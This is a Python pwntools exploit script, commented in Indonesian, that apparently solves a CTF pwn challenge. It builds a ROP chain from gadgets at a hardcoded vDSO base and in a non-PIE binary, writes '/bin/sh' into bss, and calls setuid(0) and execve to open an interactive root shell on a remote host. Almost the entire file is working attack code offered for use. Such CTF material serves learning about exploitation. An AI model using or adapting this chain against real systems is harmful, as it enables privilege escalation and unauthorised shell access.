#!/usr/bin/python3


# NOTICE:
# Soal ini aslinya intendednya ret2vDSO, tapi karena probset skill isu
# jadinya pas kompe unintended bisa disolve pake ret2libc wkwkwk,
# versi yang sudah diperbaiki ada di final/pwn/Broken v2.0


from pwn import *

if len(sys.argv) < 3:
    log.info(f"Usage: python3 {sys.argv[0]} <host> <port>")
    sys.exit(1)

HOST = sys.argv[1]
PORT = int(sys.argv[2])

BINARY = './vuln'
elf = context.binary = ELF(BINARY)

p = remote(HOST, PORT)

# karena /proc/sys/kernel/randomize_va_space = 0,
# maka vDSO base pada kernel remote bersifat static,
# sehingga bisa didapatkan dengan cara:
# "cat /proc/<pidof_vuln>/maps | grep vdso"
# dan basenya tidak akan berubah walau vuln dijalankan
# berulang kali
vdso_base = 0x7ffff7fc3000

# selanjutnya vdso dapat di-dump dan dianalisis di lokal.
# berikut beberapa gadget rop berguna yang ada di vdso.bin:
# 0x00000000000009e1: pop r12; pop rbp; ret;
# 0x0000000000000916: mov dword ptr [rdi], eax; ret;
# 0x0000000000000c6a: syscall; ret;
POP_R12_POP_RBP = vdso_base + 0x9e1
MOV_DWORD_PTR_RDI_EAX = vdso_base + 0x916
SYSCALL = vdso_base + 0xc6a

# di dalam vuln juga terdapat gadget-gadget berguna
# untuk membuat rop chain nantinya:
# 0x000000000040113a: pop rax; ret;
# 0x000000000040113c: mov rdi, r12; ret;
# 0x0000000000401144: mov rdx, r12; ret;
# 0x0000000000401140: mov rsi, r12; ret;
# 0x000000000040101a: ret;
POP_RAX = 0x40113a
MOV_RDI_R12 = 0x40113c
MOV_RSI_R12 = 0x401140
MOV_RDX_R12 = 0x401144
RET = 0x40101a

# karena vuln bukan PIE, maka kita bisa
# langsung mendapatkan address writable seperti bss
# untuk menulis string "/bin/sh" dan juga argv nantinya.
bss = 0x404010

# offset ke RIP pertama (tes pakai cyclic -l):
offset = 72



# =========================
# ROP helper functions
# =========================

# agar lebih mudah dibaca, 
# kita bisa membuat fungsi helper
# dari rangkaian rop gadget di atas

def pop_rax(value):
    return flat(
        POP_RAX,
        value
    )


def pop_r12(value):
    return flat(
        POP_R12_POP_RBP,
        value,
        0x0      # dummy rbp
    )


def set_rdi(value):
    return flat(
        pop_r12(value),
        MOV_RDI_R12
    )


def set_rsi(value):
    return flat(
        pop_r12(value),
        MOV_RSI_R12
    )


def set_rdx(value):
    return flat(
        pop_r12(value),
        MOV_RDX_R12
    )


def syscall():
    return flat(
        SYSCALL
    )

def write_dword(addr, value):
    return flat(
        pop_rax(value),
        set_rdi(addr),
        MOV_DWORD_PTR_RDI_EAX
    )

def write_qword(addr, value):
    return flat(
        write_dword(addr, value & 0xffffffff),
        write_dword(addr+4, value >> 32)
    )


# =========================
# Payload construction
# =========================

payload = flat(
    b'A'*offset,
    
    # write "bin/sh" ke bss+0x0
    write_qword(bss, u64(b"/bin/sh\x00")),

    # write argv (berisi alamat "/bin/sh" and NULL) ke bss+0x8
    # argv[0] = alamat "/bin/sh"
    write_qword(bss+8, bss),
    # argv[1] = NULL
    write_qword(bss+16, 0),

    # setuid(0):
    pop_rax(105),
    set_rdi(0),
    syscall(),
    
    # execve("/bin/sh", argv, NULL)
    pop_rax(59),
    set_rdi(bss),
    set_rsi(bss+8),
    set_rdx(0),
    syscall()
)

log.info(f"Payload length: {len(payload)}")
log.info(f"Payload (in raw bytes): {payload[:48]}...")
log.info(f"Payload (in base64): {b64e(payload)[:48]}...")

# dump payload dalam base64 ke file payload.b64
open("payload.b64", "w").write(b64e(payload))

log.info("Waiting for shell prompt...")

# tunggu shell prompt
p.recvuntil(b'$ ')

# send payload dalam base64
# dan pastikan stdin tetap terbuka
# agar shellnya tidak langsung mati
cmd = f"(echo {b64e(payload)} | base64 -d; cat) | ./vuln".encode()

log.success(f"Sending: {cmd[:48]}...")

p.sendline(cmd)

p.interactive()
